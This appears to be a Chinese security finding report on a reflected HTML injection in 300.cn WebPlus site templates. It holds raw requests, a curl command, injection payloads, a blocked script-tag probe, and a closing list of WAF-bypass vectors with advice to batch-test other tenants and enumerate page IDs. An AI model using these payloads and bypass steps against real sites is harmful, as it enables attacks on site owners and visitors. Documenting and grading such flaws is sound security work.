# 300.cn WebPlus 云建站模板：原始 query 未转义反射进 <head> 三处属性

## 指纹
- 300.cn / WebPlus SaaS 云建站下发模板；`<head>` 内三处同源回显：
  1. `<link rel="canonical" href="http://<site><PATH>?<RAW_QUERY>"/>`
  2. `<meta name="mobile-agent" content="format=[wml|xhtml|html5];url=http://m.<site><PATH>?<RAW_QUERY>" />`
  3. `<link href="http://m.<site><PATH>?<RAW_QUERY>" rel="alternate" media="only screen and (max-width: 640px)" />`
- 已在两条路径上确认（同一 IP、同一租户、同一模板）：
  - 站内搜索结果页 `/globalSearch_2.html`（参数 `keywords`）
  - 详情页 `/seo_details/<19位数字>.html`（参数 `keywords`，任意名均可，回显整串 query）
- 页面含 `<meta name="SiteName" ...>`，体积 ≈290KB；同一 IP 常见多租户 vhost（Host 头切换）。

## 原理
后端把请求行的**原始 query string 整串**（而非取参后转义）拼进上述三处属性值，未做 HTML 实体转义。
因此 `keywords="` 会关闭属性，后续内容落在 `<head>` 的标签上下文里 → 反射型 HTML 注入（XSS 原语）。
编码形态（`%22`）不会被解码后闭合，说明回显的是原始请求串。

## 复现（实测报文）

### 1. 基线：普通字符串
```
GET /globalSearch_2.html?keywords=zzq7731 HTTP/1.1
Host: <VHOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```
→ `HTTP/1.1 200 OK`，`Server: nginx`，chunked，body ≈293668B；
`<link rel="canonical" href="http://<site>/globalSearch_2.html?keywords=zzq7731"/>`

```
GET /seo_details/<ID>.html HTTP/1.1
Host: <VHOST>
```
→ `200`，解压后 292122B，canonical 不带 query。

中文基线 `keywords=抗肿瘤`（编码后发出）→ 200，canonical 里回显 `%E6%8A%97%E8%82%BF%E7%98%A4`。

### 2. 注入：未编码的 `"` 与 `<`
```
curl -s --path-as-is -g --noproxy '*' --http1.1 -A "$UA" \
  -H 'Host: <VHOST>' -o xss.html -w '%{http_code} %{size_download}\n' \
  'http://<IP>/globalSearch_2.html?keywords="><p>zzq7731'
```
→ `200`，正文三处同形：
```html
<link rel="canonical" href="http://<site>/globalSearch_2.html?keywords="><p>zzq7731"/>
<meta name="mobile-agent" content="format=[wml|xhtml|html5];url=http://m.<site>/globalSearch_2.html?keywords="><p>zzq7731" />
<link href="http://m.<site>/globalSearch_2.html?keywords="><p>zzq7731" rel="alternate" media="only screen and (max-width: 640px)" />
```

详情页同模板（finding#666 实测，2026-11-09 08:34–08:36 UTC）：
```
GET /seo_details/<ID>.html?keywords="><p>zzq8910 HTTP/1.1
Host: <VHOST>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
```
→ `HTTP/1.1 200 OK`，`Server: nginx`，chunked/gzip，解压后 **292188B**，正文原文：
```html
<link rel="canonical" href="http://www.<site>/seo_details/<ID>.html?keywords="><p>zzq8910"/>
<meta name="mobile-agent" content="format=[wml|xhtml|html5];url=http://m.<site>/seo_details/<ID>.html?keywords="><p>zzq8910" />
<link href="http://m.<site>/seo_details/<ID>.html?keywords="><p>zzq8910" rel="alternate" media="only screen and (max-width: 640px)" />
```
响应头：**无 CSP、无 X-Frame-Options、无 X-Content-Type-Options**。

体积对照（同一页面）：
| 请求 | 体积 |
|---|---|
| 无 query | 292122B |
| `?x=1` | 292117B（canonical 带 `?x=1`） |
| `?keywords="><p>zzq8910` | 292188B |

→ query 被逐字节反射，非固定模板文本。

### 3. 阴性对照：百分号编码
```
GET /globalSearch_2.html?keywords=%22
```
→ `200`，回显为字面量 `keywords=%22`，属性**未**闭合。

### 4. WAF 边界：`<script>` 被 444 专杀
```
GET /seo_details/<ID>.html?keywords="><script>alert(document.domain)</script> HTTP/1.1
Host: <VHOST>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
```
→ `HTTP/1.1 444 No Response`，`Server: nginx`，**0 字节**。
同一时刻上一步的 `<p>` 载荷仍正常 200 → 确认是载荷内容触发，不是链路问题。

## 结果判定
| 请求 | 期望 |
|---|---|
| `keywords=zzq7731` | 200，普通反射 |
| `keywords="><p>zzq7731` | 200，同一串出现在 canonical/mobile-agent/alternate 三处，属性闭合 |
| `keywords=%22` | 200，`keywords=%22` 原样回显，不闭合 |
| `keywords="><script>...</script>` | 444/0 字节（本例）→ 只能定级 HTML 注入 |

三者（前三条）同时成立即确认为未转义反射注入。

## 定级与边界（实测结论）
- **确认**：反射型 HTML 注入 / XSS 原语，属性闭合后可在 `<head>` 注入任意标签（`<p>` 已实测）。
- **未确认**：脚本执行。`<script>` 载荷被前置边缘层直接 444 丢弃；`<svg onload>` / `<img onerror>` 等向量因本次源端封禁未能判定。
- 响应无 CSP / XFO / XCTO，浏览器侧无阻断条件，瓶颈只在边缘 WAF。
- 定级 low（HTML 注入），不要写成"可利用反射型 XSS"。

## 后续可试方向
1. 换编码/变形绕过 444：HTML 实体、大小写混写、`<scr<script>ipt>`、`</title><script>`、SVG/MathML 命名空间、`<iframe srcdoc>`、`<meta http-equiv=refresh>`（head 内有效）。
2. 属性内无引号路径：若某租户只在 `content=` 里回显，试 `x onmouseover=` 而非闭合标签。
3. 同模板由 300.cn 下发 —— 命中一个租户后，用同一 IP 上其他 vhost（Host 头）与其他路径批量验证；不同租户 WAF 策略可能不同。
4. 详情页 ID 可枚举：`/seo_details/<id>.html` 在拿到任意有效 ID 后即可横向试其他 ID。